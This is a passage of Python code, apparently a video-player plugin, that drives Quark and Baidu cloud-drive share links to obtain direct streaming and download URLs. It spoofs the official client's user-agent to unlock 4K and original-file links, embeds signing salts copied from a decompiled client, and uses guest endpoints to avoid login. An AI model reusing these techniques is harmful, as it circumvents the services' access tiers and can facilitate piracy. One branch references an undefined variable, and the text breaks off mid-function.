# =====================================================================

QUARK_HOST = "https://pan.quark.cn/"
QUARK_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
# 夸克桌面客户端 UA：与 CWP 原版 jar 完全一致（w.g() 里硬编码）。
# 夸克按 UA 决定码率档位：普通浏览器 UA 只给 480p；quark-cloud-drive 客户端 UA
# 才返回完整 4k/2k/超清 m3u8 与原文件直链。
UA_DL = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
         "(KHTML, like Gecko) quark-cloud-drive/2.5.20 Chrome/100.0.4896.160 "
         "Electron/18.3.5.4-b478491100 Safari/537.36 Channel/pckk_other_ch")
CACHE_FOLDER = "ftv-cache"
_QK_KEEP_CK = {"__puus", "_UP_A4A_11_", "__uid", "__kp", "__pus", "tfstk"}

# ---- 免登录(游客)直链播放：share_fid_token + fid 直接换公开 CDN 直链 ----
# 实测：公开分享用 pwd_id 换游客 stoken(免登录)→列目录→rich_text/preview 即返回
# dl-c-*.drive.quark.cn 直链，206 分段、6 小时有效、裸请求可播，无需 Cookie/会员。
QK_RICH_PREVIEW = "https://drive.quark.cn/1/clouddrive/share/sharepage/rich_text/preview"
QK_VIDEO_PREVIEW = "https://drive.quark.cn/1/clouddrive/share/sharepage/video/preview"
QK_GUEST_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
               "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")


def _iter_video_urls(obj):
    """递归产出 video/preview data 中的 http(s) 直链（供免登录回退通道用）。"""
    if isinstance(obj, str):
        if obj.startswith("http"):
            yield obj
    elif isinstance(obj, dict):
        for v in obj.values():
            yield from _iter_video_urls(v)
    elif isinstance(obj, (list, tuple)):
        for v in obj:
            yield from _iter_video_urls(v)



def qk_prune_cookie(s):
    if not s:
        return ""
    out = {}
    for item in s.split(";"):
        item = item.strip()
        if not item or "=" not in item:
            continue
        k, v = item.split("=", 1)
        k, v = k.strip(), v.strip()
        if k.lower() in ("path", "domain", "expires", "max-age", "samesite", "secure", "httponly"):
            continue
        if k in _QK_KEEP_CK or v:
            out[k] = v
    return "; ".join("%s=%s" % (k, v) for k, v in out.items())


def qk_parse_share(url):
    if not url:
        return ("", "")
    m = re.search(r"/s/([^/?#]+)", url)
    sid = m.group(1) if m else ""
    pwd = ""
    m2 = re.search(r"[?&]pwd=([a-zA-Z0-9]{4,6})(?=[&#]|\s|$)", url)
    if m2:
        pwd = m2.group(1)
    return (sid, pwd)


def is_quark_link(url):
    return isinstance(url, str) and bool(re.search(r"pan\.quark\.cn/s/[a-zA-Z0-9]+", url or ""))


class Quark(object):
    ENABLE_ALL_RESOLUTIONS = False
    RES_NAME = {"4k": "4K", "super": "超清", "high": "高清", "low": "标清"}

    def __init__(self, cookie=""):
        self._cookie = ""
        self._last = 0
        self._interval = 15 * 60
        if cookie:
            self.set_cookie(cookie)

    def set_cookie(self, cookie):
        ck = (cookie or "").replace("\r", "").replace("\n", "").strip()
        if ck:
            ck = self._refresh(ck) or ck
        self._cookie = qk_prune_cookie(ck)
        self._last = int(time.time())
        kv_set("quarkcookie", self._cookie)
        log("夸克 cookie 长度", len(self._cookie))

    def get_cookie(self):
        if not self._cookie:
            self._cookie = kv_get("quarkcookie", "")
        if not self._cookie:
            return ""
        now = int(time.time())
        if now - self._last < self._interval:
            return self._cookie
        new = self._refresh(self._cookie)
        if new:
            self._last = now
            if new != self._cookie:
                self._cookie = new
                kv_set("quarkcookie", new)
            return new
        self._cookie = ""
        kv_set("quarkcookie", "")
        return ""

    def _refresh(self, ck):
        if not ck:
            return ""
        r = http("https://drive-pc.quark.cn/1/clouddrive/devices/ever_login"
                 "?pr=ucpro&fr=pc&uc_param_str=&device_platform=PC_APP",
                 headers={"Cookie": ck, "Referer": "https://pan.quark.cn/"})
        d = r.json({}) or {}
        if d.get("status") == 401:
            log("夸克 cookie 已彻底失效 401")
            return ""
        sc = r.headers.get("set-cookie") or ""
        m = re.search(r"__puus=([^;]+)", sc)
        if m:
            new = m.group(1)
            if "__puus=" in ck:
                ck = re.sub(r"__puus=[^;]*", "__puus=" + new, ck)
            else:
                ck += "; __puus=" + new
        return qk_prune_cookie(ck)

    def headers(self):
        return {"User-Agent": QUARK_UA, "Cookie": self.get_cookie(), "Referer": QUARK_HOST}

    def check(self):
        if not self.get_cookie():
            return (False, "未配置或已失效")
        r = http("https://drive-pc.quark.cn/1/clouddrive/member?pr=ucpro&fr=pc&uc_param_str="
                 "&fetch_subscribe=true&_ch=home&fetch_identity=true", headers=self.headers())
        d = r.json({}) or {}
        if d.get("status") == 401 or d.get("code") == 401:
            return (False, "Cookie 已失效(401)")
        return (True, "有效")

    def get_stoken(self, share_link):
        sid, pwd = qk_parse_share(share_link)
        if not sid:
            return ("", "", "未找到 shareId")
        r = http("https://drive-h.quark.cn/1/clouddrive/share/sharepage/token?pr=ucpro&fr=pc&uc_param_str=",
                 method="POST", headers=self.headers(), data={"pwd_id": sid, "passcode": pwd})
        d = r.json({}) or {}
        st = (d.get("data") or {}).get("stoken") or ""
        return (sid, st, d.get("message") or "")

    def share_detail(self, share_id, stoken, pdir_fid="0"):
        # [分页修复] 夸克 API 每页最多返回 100 条（无视 _size=200），
        # 必须自动翻页，否则超过 100 个文件的文件夹会漏掉后面的集数。
        all_items = []
        first_data = {}
        page = 1
        while page <= 100:
            params = {"pr": "ucpro", "fr": "pc", "uc_param_str": "", "ver": "2",
                      "pwd_id": share_id, "stoken": stoken, "pdir_fid": pdir_fid,
                      "force": "0", "_page": str(page), "_size": "100",
                      "_sort": "file_type:asc,file_name:asc"}
            url = "https://drive-h.quark.cn/1/clouddrive/share/sharepage/detail?" + to_query(params)
            r = http(url, headers=self.headers())
            d = r.json({}) or {}
            if not first_data:
                first_data = d
            if d.get("status") != 200 or d.get("code") != 0:
                break
            lst = ((d.get("data") or {}).get("list") or [])
            all_items.extend(lst)
            # 不足一页说明到头了；同时用 total/page_count 做二次保险
            if len(lst) < 100:
                break
            page += 1
        if all_items:
            first_data.setdefault("data", {})["list"] = all_items
        return first_data

    def scan_share(self, share_link):
        sid, stoken, msg = self.get_stoken(share_link)
        if not stoken:
            if "密码" in (msg or "") or "passcode" in (msg or ""):
                raise RuntimeError("分享链接需要提取码，请带上 ?pwd=xxxx 一起发")
            raise RuntimeError(msg or "获取分享 token 失败（链接可能已失效）")
        movie = ""
        videos = []
        queue = ["0"]
        seen = set()
        while queue:
            fid = queue.pop(0)
            if fid in seen:
                continue
            seen.add(fid)
            d = self.share_detail(sid, stoken, fid)
            if d.get("status") != 200 or d.get("code") != 0:
                continue
            for it in ((d.get("data") or {}).get("list") or []):
                if it.get("dir"):
                    if not movie or fid == "0":
                        movie = it.get("file_name") or movie
                    queue.append(it.get("fid"))
                elif is_video_or_music(it.get("file_name") or "", it.get("size") or 0):
                    # 移植 jar 的 iso 识别：目录列表自带 format_type
                    # （如 application/x-iso9660-image），比 file/download 阶段更早拿到。
                    _ft = str(it.get("format_type") or "").lower()
                    _fn = str(it.get("file_name") or "").lower()
                    _is_iso = ("iso" in _ft) or _fn.endswith(".iso")
                    videos.append({
                        "fid": it.get("fid"),
                        "file_name": it.get("file_name") or "",
                        "pdir_fid": it.get("pdir_fid") or "",
                        "size": it.get("size") or 0,
                        "share_fid_token": it.get("share_fid_token") or "",
                        "shareId": sid,
                        "stoken": stoken,
                        "is_iso": _is_iso,
                        "ftype": _ft,   # [整夹屏蔽] 夸克 format_type，识别 RAR 防和谐
                    })
        if not movie and videos:
            movie = re.sub(r"\.\w+$", "", videos[0]["file_name"])
        return (movie, videos)

    def _req_json(self, url, method="GET", data=None):
        r = http(url, method=method, headers=self.headers(), data=data)
        d = r.json({}) or {}
        if d.get("status") == 401 or d.get("code") == 401:
            raise RuntimeError("夸克网盘 Cookie 已失效(401)，请重新登录")
        return d

    def list_files(self, pdir_fid="0", size=200, page=1):
        url = ("https://drive-pc.quark.cn/1/clouddrive/file/sort?pr=ucpro&fr=pc&uc_param_str="
               "&pdir_fid=%s&_page=%s&_size=%s&_fetch_total=1&_fetch_sub_dirs=0"
               "&_sort=file_type:asc,updated_at:desc&fetch_all_file=1&fetch_risk_file_name=1"
               % (pdir_fid, page, size))
        d = self._req_json(url)
        return (d.get("data") or {}).get("list") or []

    def find_folder(self, name, pdir_fid="0"):
        for it in self.list_files(pdir_fid):
            if it.get("dir") and it.get("file_name") == name:
                return it.get("fid")
        return ""

    def delete(self, fids):
        if not fids:
            return False
        d = self._req_json("https://drive-pc.quark.cn/1/clouddrive/file/delete?pr=ucpro&fr=pc&uc_param_str=",
                           method="POST",
                           data={"action_type": 2, "filelist": list(fids), "exclude_fids": []})
        return d.get("status") == 200 and d.get("code") == 0

    def create_folder(self, name, pdir_fid="0"):
        old = self.find_folder(name, pdir_fid)
        if old:
            self.delete([old])
        d = self._req_json("https://drive-pc.quark.cn/1/clouddrive/file?pr=ucpro&fr=pc&uc_param_str=",
                           method="POST",
                           data={"pdir_fid": pdir_fid, "file_name": name,
                                 "dir_path": "", "dir_init_lock": False})
        if d.get("status") == 200 and d.get("code") == 0 and d.get("data"):
            return d["data"].get("fid")
        raise RuntimeError("夸克创建文件夹失败: %s" % (d.get("message") or "未知"))

    def save(self, fid, share_fid_token, pdir_fid, share_id, stoken, to_pdir_fid="0"):
        d = self._req_json("https://drive-h.quark.cn/1/clouddrive/share/sharepage/save?pr=ucpro&fr=pc&uc_param_str=",
                           method="POST",
                           data={"fid_list": [fid], "fid_token_list": [share_fid_token],
                                 "pdir_fid": pdir_fid, "pwd_id": share_id, "scene": "link",
                                 "stoken": stoken, "to_pdir_fid": to_pdir_fid})
        tr = ((d.get("data") or {}).get("task_resp") or {})
        inner = tr.get("data") or {}
        sa = inner.get("save_as") or {}
        fids = sa.get("save_as_top_fids") or sa.get("save_as_select_top_fids") or []
        if fids:
            return fids[0]
        raise RuntimeError("夸克转存失败: %s" % (d.get("message") or "未知"))

    def play_urls(self, fid):
        h = self.headers()
        h["User-Agent"] = UA_DL
        r = http("https://drive-pc.quark.cn/1/clouddrive/file/v2/play?pr=ucpro&fr=pc&uc_param_str=",
                 method="POST", headers=h,
                 data={"fid": fid, "resolutions": "normal,low,high,super,2k,4k",
                       "supports": "fmp4,m3u8"})
        d = r.json({}) or {}
        if d.get("status") == 401 or d.get("code") == 401:
            raise RuntimeError("夸克网盘 Cookie 已失效(401)，请重新登录")
        data = d.get("data") or {}
        vl = data.get("video_list") or []
        for v in vl:
            v["file_name"] = data.get("file_name")
        return vl

    def best_url(self, fid, resolution="4k"):
        vl = self.play_urls(fid)
        if not vl:
            raise RuntimeError("夸克获取播放链接失败")
        order = ["4k", "2k", "super", "high", "normal", "low"]
        if resolution in order:
            order.remove(resolution)
            order.insert(0, resolution)
        for want in order:
            for v in vl:
                if v.get("accessable") is False:
                    continue
                if v.get("resolution") == want and (v.get("video_info") or {}).get("url"):
                    return v["video_info"]["url"]
        for v in vl:
            if v.get("accessable") is not False and (v.get("video_info") or {}).get("url"):
                return v["video_info"]["url"]
        raise RuntimeError("夸克直链为空")

    def acquire_dl_token(self):
        """从夸克会话接口换下载凭证 token（对应 CWP 原版 w.n()）。"""
        ts = int(time.time() * 1000)
        body = {"conversation_id": "300000%d" % ts,
                "conversation_type": 3,
                "msg_id": "%d000" % ts}
        h = {"User-Agent": UA_DL, "Referer": "https://pan.quark.cn/",
             "Content-Type": "application/json", "Cookie": self.get_cookie()}
        r = http("https://drive-social-api.quark.cn/1/clouddrive/chat/conv/file/"
                 "acquire_dl_token?pr=ucpro&fr=pc&sys=darwin&ve=3.19",
                 method="POST", headers=h, data=body)
        d = r.json({}) or {}
        if d.get("status") == 200 and d.get("code") == 0:
            return ((d.get("data") or {}).get("token") or "")
        return ""

    def download_url_direct(self, fid, share_fid_token, share_id, stoken):
        """无限直链：不转存，直接用 file/download 拿下载直链（对应 w.hh()）。"""
        body = {"fids": [fid], "fids_token": [share_fid_token],
                "pwd_id": share_id, "stoken": stoken or "",
                "speedup_session": ""}
        tk = self.acquire_dl_token()
        if tk:
            body["token"] = tk
        h = self.headers()
        h["User-Agent"] = UA_DL
        r = http("https://drive-pc.quark.cn/1/clouddrive/file/download?pr=ucpro&fr=pc",
                 method="POST", headers=h, data=body)
        d = r.json({}) or {}
        if d.get("status") == 401 or d.get("code") == 401:
            raise RuntimeError("夸克网盘 Cookie 已失效(401)，请重新登录")
        data = d.get("data") or []
        if isinstance(data, dict):
            data = [data]
        for it in data:
            u = it.get("download_url") or ""
            if u:
                return u
        return ""

    def refresh_share_token(self, fid, share_id, stoken, pdir_fid=""):
        """刷新一次性 share_fid_token。

        夸克的 share_fid_token 是一次性的：详情页解析时拿到的 token 等到用户真正点播放
        时往往已失效（file/download 返回 403「token校验异常」），尤其 mp3 伪装防和谐资源
        只能走无限直链、无法靠 play_urls 兜底。播放前重新列一次目录、取当前有效 token。
        """
        if not (fid and share_id and stoken):
            return ""
        try:
            for pf in dict.fromkeys([pdir_fid or "0", "0"]):
                d = self.share_detail(share_id, stoken, pf)
                if d.get("status") != 200 or d.get("code") != 0:
                    continue
                for it in ((d.get("data") or {}).get("list") or []):
                    if it.get("fid") == fid:
                        return it.get("share_fid_token") or ""
        except Exception as e:
            log("夸克刷新share_fid_token失败", str(e)[:120])
        return ""

    # ---- 免登录(游客)直链播放 ----
    def _guest_direct(self, fid, share_fid_token, share_id, stoken):
        """游客直链：先用 rich_text/preview 换公开 CDN 直链；失败回退 video/preview。

        成功返回直链 url；失败返回 ""。全程不带 Cookie，仅靠 fid + 一次性
        share_fid_token + pwd_id(stoken) 由服务端签发公开 CDN 地址。
        """
        if not (fid and share_id):
            return ""
        h = {"User-Agent": QK_GUEST_UA,
             "Accept": "application/json, text/plain, */*",
             "Referer": "https://vt.quark.cn/", "Origin": "https://vt.quark.cn",
             "x-clouddrive-st": "null"}
        # 两种共存：rich_text/preview 接口带不带 Cookie 都返回可分片 dl-c-* 节点。
        # 有 Cookie 时带上，保持登录态身份（Cookie 注入真正生效）；无 Cookie 走游客。
        _ck = self.get_cookie()
        if _ck:
            h["Cookie"] = _ck
        params = {"fid": fid, "fid_token": share_fid_token or "",
                  "fr": "h5", "pr": "ucpro", "pwd_id": share_id, "stoken": stoken or ""}
        # 主通道：rich_text/preview
        try:
            url = QK_RICH_PREVIEW + "?" + to_query(params)
            r = http(url, headers=h)
            d = r.json({}) or {}
            if d.get("code") == 0:
                u = (d.get("data") or {}).get("download_url") or ""
                if u and u.startswith("http"):
                    return u
        except Exception as e:
            log("夸克游客rich预览失败", str(e)[:100])
        # 回退：video/preview（多组 host/fr/site）
        attempts = [("https://drive.quark.cn/1/clouddrive", "h5", "https://vt.quark.cn"),
                    ("https://drive.quark.cn/1/clouddrive", "pc", "https://pan.quark.cn"),
                    ("https://drive-h.quark.cn/1/clouddrive", "h5", "https://pan.quark.cn")]
        vp = dict(params)
        vp["resolution"] = "low,normal,high,super,2k,4k"
        vp["supports"] = "fmp4,m3u8,dolby_vision"
        for base, fr, site in attempts:
            try:
                hp = dict(h)
                hp["Referer"], hp["Origin"] = site + "/", site
                vp["fr"] = fr
                r = http(base + "/share/sharepage/video/preview?" + to_query(vp), headers=hp)
                if "text/html" in (r.headers.get("Content-Type") or "").lower():
                    continue
                d = r.json({}) or {}
                if d.get("code") != 0:
                    continue
                for u in _iter_video_urls(d.get("data") or {}):
                    if "drive.quark.cn" in u or "dl-c-" in u:
                        return u
            except Exception:
                continue
        return ""

    def _play_from_guest(self, info, resolution=None):
        """无 Cookie 时的播放入口：游客直链 + 6 小时到期自动刷新。"""
        fid = info.get("fid")
        sid = info.get("shareId") or ""
        st = info.get("stoken") or ""
        tok = info.get("share_fid_token") or ""
        # share_fid_token 一次性，播放前先尝试刷新一次
        fresh = self.refresh_share_token(fid, sid, st, info.get("pdir_fid") or "")
        toks = list(dict.fromkeys([t for t in (fresh, tok) if t]))
        u = ""
        used_tok = ""
        for t in (toks or [""]):
            u = self._guest_direct(fid, t, sid, st)
            if u:
                used_tok = t
                break
        if not u:
            raise RuntimeError("夸克免登录直链失败（分享可能需登录/已失效），可尝试配置 Cookie")
        def _guest_refresh(_fid=fid, _sid=sid, _st=st, _t=used_tok, _pf=info.get("pdir_fid") or ""):
            try:
                nt = self.refresh_share_token(_fid, _sid, _st, _pf) or _t
                nu = self._guest_direct(_fid, nt, _sid, _st)
                return (nu, {"User-Agent": UA_DL, "Referer": "https://pan.quark.cn/"}) if nu else ("", {})
            except Exception as _e:
                log("夸克游客直链刷新失败", str(_e)[:100])
                return ("", {})
        # 两种共存：dl-c-* 节点支持 Range 分片(206)，多线程有速度。
        # 有 Cookie 时带上，保持登录态身份；无 Cookie 走游客。实测带不带 Cookie 都能 206。
        ph = {"User-Agent": UA_DL, "Referer": "https://pan.quark.cn/", "Accept": "*/*"}
        _ck = self.get_cookie()
        if _ck:
            ph["Cookie"] = _ck
        if not _should_direct(u, info):
            pu = build_mt_url(u, ph, info.get("thread") or _QUARK_THREAD, info.get("chunk"), refresh=_guest_refresh)
            return jdumps({"parse": 0, "url": pu, "header": ph, "format": _qk_format(info)})
        # __RAR5_DIRECT_GUARD__ 直出前也探测 RAR5，防 direct=1 绕过屏蔽
        try:
            if probe_rar5(u):
                return jdumps({"parse": 0, "url": "", "error": _RAR5_TIP})
        except Exception:
            pass
        return jdumps({"parse": 0, "url": u, "header": ph, "format": _qk_format(info)})

    def play_from_info(self, info, resolution=None):
        if isinstance(info, str):
            info = jloads(info, {}) or {}
        res = resolution or info.get("res") or "4k"
        mode = info.get("mode") or ""
        # 对齐盘搜的夸克线路逻辑：按有无 Cookie 分流。
        #   无 Cookie（或显式 guest）→「无限」线路，走游客直链（rich_text/preview 的
        #     dl-c-* 公开 CDN，206 分片、6 小时自动刷新）。
        #   有 Cookie →「原画」线路，走登录态 file/download 源直链，失败再转存兜底。
        # 注意：显示名"原画/无限"由 quark_detail_from_links 按 Cookie 切换，
        # 这里只按 Cookie 决定实际取链通道，两者保持同一判断口径。
        if info.get("guest") or not self.get_cookie():  # [换血-龙龙网盘] 有CK走file/download登录态真原画
            try:
                return self._play_from_guest(info, resolution=res)
            except Exception as e:
                log("夸克免登录播放失败，尝试登录态链路", str(e)[:120])
                # 免登录失败且有 Cookie 时继续走下面登录态；无 Cookie 则直接返回错误
                if not self.get_cookie():
                    return jdumps({"parse": 0, "url": "", "error": str(e)[:200]})
        if "无限" in mode:
            fid = info.get("fid")
            sid = info.get("shareId")
            st = info.get("stoken")
            def _qk_refresh(_fid=fid, _sid=sid, _st=st,
                            _pf=info.get("pdir_fid") or ""):
                # 直链过期(401/403/410/412)时本地代理调它重取新直链：先刷
                # 一次性 share_fid_token，再调 file/download；失败回 ("", {})。
                try:
                    _tok = self.refresh_share_token(_fid, _sid, _st, _pf) or info.get("share_fid_token", "")
                    if not _tok:
                        return ("", {})
                    _u = self.download_url_direct(_fid, _tok, _sid, _st)
                    if not _u:
                        return ("", {})
                    _h = self.headers()
                    _h["User-Agent"] = UA_DL
                    return (_u, _play_header(_u, _h))
                except Exception as _e:
                    log("夸克刷新直链失败", str(_e)[:120])
                    return ("", {})
            # token 候选：优先播放前实时刷新的一次性 token，其次详情页缓存的旧 token
            fresh_tok = self.refresh_share_token(fid, sid, st, info.get("pdir_fid") or "")
            toks = list(dict.fromkeys([t for t in (fresh_tok, info.get("share_fid_token", "")) if t]))
            for tok in toks:
                try:
                    u = self.download_url_direct(fid, tok, sid, st)
                    if u:
                        h = self.headers()
                        h["User-Agent"] = UA_DL
                        # 默认多线程（对齐 jar 解决卡顿）；保留 Cookie 供签名直链鉴权
                        if not _should_direct(u, info):
                            ph = _play_header(u, h)
                            pu = build_mt_url(u, ph, info.get("thread") or _QUARK_THREAD, info.get("chunk"),
                                              refresh=_qk_refresh)
                            return jdumps({"parse": 0, "url": pu, "header": ph, "format": _qk_format(info)})
                        # __RAR5_DIRECT_GUARD__ 直出前也探测 RAR5，防 direct=1 绕过屏蔽
                        try:
                            if probe_rar5(u):
                                return jdumps({"parse": 0, "url": "", "error": _RAR5_TIP})
                        except Exception:
                            pass
                        return jdumps({"parse": 0, "url": u, "header": h, "format": _qk_format(info)})
                except Exception as e:
                    log("夸克无限直链失败(token=%s...)" % tok[:8], str(e)[:120])
            log("夸克无限直链全部失败，回退转存")

        folder = self.create_folder(CACHE_FOLDER)
        new_fid = self.save(info.get("fid"), info.get("share_fid_token", ""),
                            info.get("pdir_fid") or "0", info.get("shareId"),
                            info.get("stoken"), folder)
        url = self.best_url(new_fid, res)
        h = self.headers()
        h["User-Agent"] = UA_DL
        if not _should_direct(url, info):
            def _qk_save_refresh(_fid=new_fid, _res=res):
                # 转存后的 fid 稳定，只需重调 file/v2/play 拿新直链。
                try:
                    _u = self.best_url(_fid, _res)
                    if not _u:
                        return ("", {})
                    _h = self.headers()
                    _h["User-Agent"] = UA_DL
                    return (_u, _play_header(_u, _h))
                except Exception as _e:
                    log("夸克刷新转存直链失败", str(_e)[:120])
                    return ("", {})
            ph = _play_header(url, h)
            pu = build_mt_url(url, ph, info.get("thread") or _QUARK_THREAD, info.get("chunk"),
                              refresh=_qk_save_refresh)
            return jdumps({"parse": 0, "url": pu, "header": ph, "format": _qk_format(info)})
        # __RAR5_DIRECT_GUARD__ 直出前也探测 RAR5，防 direct=1 绕过屏蔽
        try:
            if probe_rar5(u):
                return jdumps({"parse": 0, "url": "", "error": _RAR5_TIP})
        except Exception:
            pass
        return jdumps({"parse": 0, "url": url, "header": h, "format": _qk_format(info)})


_Q = None


def quark_get(cookie=None):
    global _Q
    if _Q is None:
        _Q = Quark(cookie or "")
    elif cookie:
        _Q.set_cookie(cookie)
    return _Q


def quark_detail_from_links(links, custom=None, resolution_list=None):
    q = quark_get()
    if isinstance(links, str):
        links = [links]
    play_from, play_url = [], []
    vod_name, content = "", ""
    _blocked_folders = []  # __RAR5_FOLDER_BLOCK__   # [逐集屏蔽] 记录剔除的 RAR5 集
    for i, link in enumerate(links):
        try:
            movie, videos = q.scan_share(link)
        except Exception as e:
            log("夸克链接失败", link[:60], e)
            continue
        if not videos:
            continue
        # [逐集屏蔽] 只剔除 RAR5 防和谐压缩包（伪装成 .7z），其余正常集全部保留。
        # format_type 由夸克 API 直接给出，零额外请求、不拖慢详情。
        # 在去重前剔除，让同一集的真7z/V2版本自动补位（如 273 集）。
        _rar_cnt = 0
        try:
            _kept = []
            for _v in videos:
                if "rar" in str(_v.get("ftype") or "").lower():
                    _rar_cnt += 1
                else:
                    _kept.append(_v)
            if _rar_cnt:
                videos = _kept
                _blocked_folders.append("%s(%d集)" % ((movie or "夸克视频")[:30], _rar_cnt))
                log(TAG, "逐集屏蔽RAR", (movie or "夸克视频")[:40], _rar_cnt)
        except Exception:
            pass
        if not vod_name:
            vod_name = movie or "夸克视频"
        content += link + "\n"
        vids = dedup_videos(sort_video_list(videos))
        resolutions = resolution_list or (list(Quark.RES_NAME.keys()) if q.ENABLE_ALL_RESOLUTIONS else ["4k"])
        urls = []
        for v in vids:
            obj = {"pan": "quark", "fid": v["fid"], "share_fid_token": v["share_fid_token"],
                   "pdir_fid": v["pdir_fid"], "shareId": v["shareId"], "stoken": v["stoken"],
                   "mode": "无限"}
            # 移植 jar：iso 文件用 video/x-iso 的 format 告诉播放器这是光盘镜像
            if v.get("is_iso"):
                obj["iso"] = 1
            urls.append("%s$%s" % (fmt_video_name(v["file_name"], v["size"]), jdumps(obj)))
        if urls:
            prefix = ("夸克#%d" % (i + 1)) if len(links) > 1 else "夸克"
            # 对齐盘搜：有 Cookie（登录态）显示"原画"，无 Cookie（游客直链）显示"无限"
            suffix = "原画" if q.get_cookie() else "无限"
            play_from.append("%s-%s" % (prefix, suffix))
            play_url.append("#".join(urls))
    if not play_from:
        if _blocked_folders:
            raise RuntimeError("夸克：这些文件夹全是 RAR 防和谐压缩包、无可播版本：%s。请换其他线路。"
                               % ("、".join(_blocked_folders)[:120]))
        raise RuntimeError("夸克：没有解析出可播放的视频（链接失效 / 需要提取码）")
    if _blocked_folders:
        content += "\n[已跳过 RAR5 防和谐集，其余集正常可播] " + "、".join(_blocked_folders)[:120]
    return {"vod_name": vod_name or "夸克视频",
            "vod_play_from": "$$$".join(play_from),
            "vod_play_url": "$$$".join(play_url),
            "vod_content": content}


# =====================================================================
# 百度网盘驱动（CWP 原版「百度无限」链路的 py 复现：share/list 签名直取，不转存）
# =====================================================================
UA_BD = ("netdisk;13.37.3;24031PN0DC;android-android;12;JSbridge4.4.0;"
         "jointBridge;1.1.0;")
BD_CHANNEL = "android_12_24031PN0DC_bd-netdisk_1026962m"
_SALT_A = "ebrcUYiuxaZv2XGu7KIYKxUrqfnOfpDF"
_SALT_B = "73CED981D0F186D12BC18CAE1684FFD5|VSRCQTF6W"
_SALT_C = "73CED981D0F186D12BC18CAE1684FFD5|VSRCQTF6W13.37.3ae5821440fab5e1a61a025f014bd8972"


def _sha1(s):
    return hashlib.sha1((s or "").encode("utf-8")).hexdigest()


def _rand(n):
    chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
    return "".join(random.choice(chars) for _ in range(n))


def _userid(cookie):
    m = re.search(r"BDUSS=([^;]+)", cookie or "")
    return m.group(1) if m else ""


def bd_parse_share(url):
    """解析 pan.baidu.com/s/1XXX?pwd=xxxx，返回 (surl, pwd)。surl 去掉前导 1。"""
    if not isinstance(url, str):
        return None
    m = re.search(r"/s/1([^?&#/\s]+)", url)
    if not m:
        m = re.search(r"share/init\?surl=1([^&\s]+)", url)
    if not m:
        return None
    surl = urllib.parse.unquote(m.group(1))
    pwd = ""
    m2 = re.search(r"[?&]pwd=([^&#\s]+)", url)
    if m2:
        pwd = urllib.parse.unquote(m2.group(1))
    return (surl, pwd)


def is_baidu_link(url):
    return isinstance(url, str) and bool(re.search(r"pan\.baidu\.com/(s/1|share/init)", url))


class Baidu(object):
    def __init__(self, cookie=""):
        self._cookie = ""
        self._bdclnd = ""
        self._shareid = ""
        self._uk = ""
        self._sekey = ""
        self._fid_map = {}
        self._get_dlink_err = ""
        if cookie:
            self.set_cookie(cookie)

    def set_cookie(self, ck):
        raw = (ck or "").strip()
        # 支持 jar 配置中心的账号 JSON：{"userId":"...","cookie":"BDUSS=...;STOKEN=...",...}
        # 自动提取 cookie 与 userId，严格对齐 jar 的配置读取方式。
        if raw.startswith("{"):
            try:
                obj = jloads(raw, None) or {}
                if isinstance(obj, dict):
                    c = obj.get("cookie") or obj.get("ck") or ""
                    if c:
                        raw = c
                    uid = obj.get("userId") or obj.get("userid") or obj.get("uk") or ""
                    if uid:
                        self._account_userid = str(uid).strip()
                        kv_set("baidu_userid", self._account_userid)
                        log("百度 userId(账号JSON)", self._account_userid)
            except Exception:
                pass
        self._cookie = raw.replace("\r", "").replace("\n", "").strip()
        kv_set("baiducookie", self._cookie)
        log("百度 cookie 长度", len(self._cookie))

    def get_cookie(self):
        if not self._cookie:
            self._cookie = kv_get("baiducookie", "")
        return self._cookie

    def headers(self, extra=None):
        h = {"User-Agent": UA_BD, "Accept": "application/json, text/plain, */*",
             "Cookie": self.get_cookie(), "Referer": "https://pan.baidu.com/",
             "Origin": "https://pan.baidu.com",
             "Content-Type": "application/x-www-form-urlencoded"}
        if extra:
            h.update(extra)
        return h

    def _plain_headers(self):
        return {"User-Agent": UA_BD, "Cookie": self.get_cookie(),
                "Referer": "https://pan.baidu.com", "Origin": "https://pan.baidu.com"}

    def verify_pwd(self, surl, pwd):
        if not pwd:
            return ""
        url = ("https://pan.baidu.com/share/verify?t=%d&surl=%s"
               "&channel=chunlei&web=1&app_id=250528&bdstoken="
               % (int(time.time() * 1000), surl))
        h = self.headers({"Content-Type": "application/x-www-form-urlencoded"})
        r = http(url, method="POST", headers=h,
                 body=urllib.parse.urlencode({"pwd": pwd}))
        d = r.json({}) or {}
        if d.get("errno") == 0:
            return d.get("randsk") or ""
        return ""

    def share_list(self, surl, bdclnd=""):
        h = self.headers({"Cookie": (self.get_cookie() + "; BDCLND=" + bdclnd).strip("; ")})
        url = ("https://pan.baidu.com/share/list?web=5&app_id=250528&desc=1"
               "&showempty=0&page=1&num=100&order=name&shorturl=%s&root=1"
               "&view_mode=1&channel=chunlei&web=1&bdstoken=" % surl)
        d = http(url, headers=h).json({}) or {}
        if d.get("errno") not in (0, None):
            return ("", "", [])
        items = d.get("list") or []
        shareid = str(d.get("share_id") or (items[0].get("share_id", "") if items else "") or "")
        uk = str(d.get("uk") or (items[0].get("uk", "") if items else "") or "")
        return (shareid, uk, items)

    def walk_list(self, shareid, uk, sekey, path="/"):
        h = self.headers({"Cookie": (self.get_cookie() + "; BDCLND=" + sekey).strip("; ")})
        url = ("https://pan.baidu.com/share/list?shareid=%s&uk=%s&sekey=%s"
               "&order=name&desc=1&showempty=0&view_mode=1&web=1&page=1&num=1000"
               "&dir=%s&channel=chunlei&web=1&app_id=250528&bdstoken="
               % (shareid, uk, urllib.parse.quote(sekey or ""), urllib.parse.quote(path)))
        d = http(url, headers=h).json({}) or {}
        return d.get("list") or []

    def get_dlink(self, fid, shareid, uk, sekey):
        """CWP jar「百度无限」链路 getVideoUrl：share/list 签名直取 dlink，不转存、不删副本。"""
        self._get_dlink_err = ""
        try:
            ck = self.get_cookie()
            bduss = _userid(ck)
            # 对齐 jar: l()=r('userId') 是账号 userId，拿不到为空串；
            # 绝不能用 BDUSS 兜底（BDUSS 当 userId 会让签名必错、share/list 无 dlink）。
            uid = self._get_userid() or ""
            t = str(int(time.time() * 1000))
            # rand = sha1(sha1(BDUSS) + userId + SALT_A + time + SALT_C)
